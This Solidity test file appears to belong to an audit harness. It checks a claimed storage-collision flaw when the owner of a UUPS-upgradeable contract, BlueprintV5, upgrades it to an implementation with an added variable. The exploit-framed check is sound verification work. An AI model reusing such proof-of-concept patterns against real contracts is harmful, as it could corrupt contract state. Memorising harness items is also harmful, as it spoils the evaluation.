// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintV5.sol";

// Hypothetical upgraded implementation that adds a new state variable
contract NewImpl_583_L09_r4 is BlueprintV5 {
    uint256 public newVariable; // added in the "upgrade"
}

contract Exploit_583_L09_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        // Owner deploys the upgraded implementation with an added variable
        NewImpl_583_L09_r4 newImpl = new NewImpl_583_L09_r4();

        // Owner (this contract) attempts the upgrade via UUPS
        bool ok;
        try blueprint.upgradeTo(address(newImpl)) {
            ok = true;
        } catch {
            ok = false;
        }

        if (ok) {
            blueprint.setNFTContractAddress(address(0xdead));
            uint256 nv = NewImpl_583_L09_r4(address(blueprint)).newVariable();
            assertTrue(nv != 0, "no corruption: claim is false");
        } else {
            assertTrue(false, "upgrade path unreachable; no storage gap issue demonstrable");
        }
    }
}

